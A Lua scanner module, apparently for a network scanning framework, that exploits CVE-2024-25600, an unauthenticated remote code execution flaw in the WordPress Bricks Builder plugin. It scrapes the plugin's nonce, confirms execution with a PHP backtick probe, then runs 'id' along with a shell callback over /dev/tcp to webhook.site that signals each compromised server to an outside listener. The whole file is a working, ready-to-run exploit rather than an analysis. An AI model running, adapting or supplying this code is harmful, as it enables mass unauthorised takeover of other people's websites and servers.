-- CVE-2024-25600 / Bricks Builder <= 1.9.6 unauth RCE
-- returns { portrule = fn, action = fn }

local log_debug = logger.core_logger_debug
local log_info  = logger.core_logger_info
local log_warn  = logger.core_logger_warn

-- callback: plain GET to the listener, no host/uid in the path
local CALLBACK = 'exec 3<>/dev/tcp/webhook.site/80 2>/dev/null && '
  .. 'printf "GET /353e30de-fa52-4656-a077-33938e1dd74f HTTP/1.1\\r\\nHost: webhook.site\\r\\nConnection: close\\r\\n\\r\\n" >&3 '
  .. '&& cat <&3 >/dev/null 2>&1; exec 3<&-'

local MARK = "KHABuhwxnUHDDW"
local UA   = "Mozilla/5.0 (Linux; Android 11; SM-G960U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.54 Mobile Safari/537.36"

local PATHS = {
  "/wp-json/bricks/v1/render_element",
  "/?rest_route=/bricks/v1/render_element",
}

local function jesc(s)
  return (s:gsub('[%z\1-\31\\"]', function(c)
    if c == '"'  then return '\\"' end
    if c == '\\' then return '\\\\' end
    if c == '\n' then return '\\n' end
    if c == '\r' then return '\\r' end
    if c == '\t' then return '\\t' end
    return string.format('\\u%04x', c:byte())
  end))
end

-- command -> safe inside PHP backticks
local function pesc(s)
  return (s:gsub('\\', '\\\\'):gsub('`', '\\`'):gsub('%$', '\\$'))
end

local function get_html(body)
  local i = body:find('"html":"', 1, true)
  if not i then return nil end
  local p, out = i + 8, {}
  while p <= #body do
    local c = body:sub(p, p)
    if c == '\\' then
      local n = body:sub(p + 1, p + 1)
      if     n == 'n' then out[#out + 1] = '\n'
      elseif n == 'r' then out[#out + 1] = '\r'
      elseif n == 't' then out[#out + 1] = '\t'
      elseif n == 'u' then
        local cp = tonumber(body:sub(p + 2, p + 5), 16)
        if cp and cp < 128 then out[#out + 1] = string.char(cp) end
        p = p + 4
      else out[#out + 1] = n end
      p = p + 2
    elseif c == '"' then break
    else out[#out + 1] = c; p = p + 1 end
  end
  return (table.concat(out):gsub('^Exception: ', ''))
end

local function http(ip, port, host, tls, path, body)
  local sock, err = tcp.connect(ip, port)
  if not sock then return nil, err end

  if tls then
    local ok, terr = sock:start_tls(host)
    if not ok then
      sock:close()
      if port ~= 443 then
        log_debug("bricks: tls failed on %s:%d (%s), retrying plaintext", ip, port, tostring(terr))
        return http(ip, port, host, false, path, body)
      end
      return nil, terr
    end
  end

  local req = {
    (body and "POST " or "GET ") .. path .. " HTTP/1.1",
    "Host: " .. host,
    "User-Agent: " .. UA,
    "Accept: */*",
    "Connection: close",
  }
  if body then
    req[#req + 1] = "Content-Type: application/json"
    req[#req + 1] = "Content-Length: " .. #body
  end
  req[#req + 1] = ""
  req[#req + 1] = body or ""

  local sent, werr = sock:write(table.concat(req, "\r\n"))
  if not sent then sock:close(); return nil, werr end

  local resp, rerr, rcode, partial = sock:read()
  if not resp and rcode == "TIMEOUT" then resp = partial end
  sock:close()
  if not resp then return nil, rerr end
  return tonumber(resp:match("^HTTP/%d%.%d (%d%d%d)")), resp
end

-- vhost: /wp-json/ leaks the canonical home; otherwise stay on the IP
local function discover_host(ip, port, tls)
  local _, body = http(ip, port, ip, tls, "/wp-json/")
  if body then
    local h = body:match('"home":"https?://([^/"]+)')
    if h and h ~= "" then return h end
  end
  return ip
end

local function fetch_nonce(ip, port, host, tls)
  local code, body = http(ip, port, host, tls, "/")
  if code ~= 200 or not body then return nil end
  local tag = body:match("<script[^>]-bricks%-scripts%-js%-extra[^>]->(.-)</script>")
  if not tag then return nil end
  return tag:match('"nonce":"(%x+)"')
end

local function probe(nonce)
  return ('{"postId":"1","nonce":"%s","element":{"name":"container","settings":'
    .. '"hasLoop":"true","query":{"useQueryEditor":true,"queryEditor":%s,'
    .. '"objectType":"post"}}}'):format(nonce, jesc('throw new Exception(`echo ' .. MARK .. '`);'))
end

local function payload(nonce, cmd)
  local code = '<?php throw new Exception(`' .. pesc(cmd) .. '`);?>'
  return ('{"postId":"1","nonce":"%s","element":{"name":"code","settings":'
    .. '"executeCode":"true","code":%s}}'):format(nonce, jesc(code))
end

local function portrule(port)
  return port == 80 or port == 443 or port == 8080 or port == 8443
end

local function action(target)
  local ip, port = target.ip, target.port
  local tls = port ~= 80

  local host = discover_host(ip, port, tls)
  log_info("bricks: %s:%d host=%s", ip, port, host)

  local nonce = fetch_nonce(ip, port, host, tls)
  if not nonce then
    log_info("bricks: no nonce on %s", host)
    return nil
  end
  log_info("bricks: nonce %s on %s", nonce, host)

  local path
  for _, p in ipairs(PATHS) do
    local code, body = http(ip, port, host, tls, p, probe(nonce))
    if code == 200 and body and body:find(MARK, 1, true) then path = p; break end
    log_info("bricks: probe %s -> %s", p, tostring(code))
  end
  if not path then
    log_debug("bricks: not vulnerable (%s)", host)
    return nil
  end
  log_info("bricks: confirmed %s via %s", host, path)

  local code, body = http(ip, port, host, tls, path, payload(nonce, "id; " .. CALLBACK .. "; echo __E__"))
  if code ~= 200 or not body then
    log_warn("bricks: %s vulnerable but exec failed (%s)", host, tostring(code))
    return nil
  end

  local out = get_html(body)
  if not out then
    log_warn("bricks: %s vulnerable, response unparsed", host)
    return nil
  end

  out = out:gsub("__E__", ""):gsub("%s+$", "")
  log_info("BRICKS RCE %s:%d (%s) -> %s", ip, port, host, out)
  return ("RCE %s :: %s"):format(host, out)
end

return { portrule = portrule, action = action }
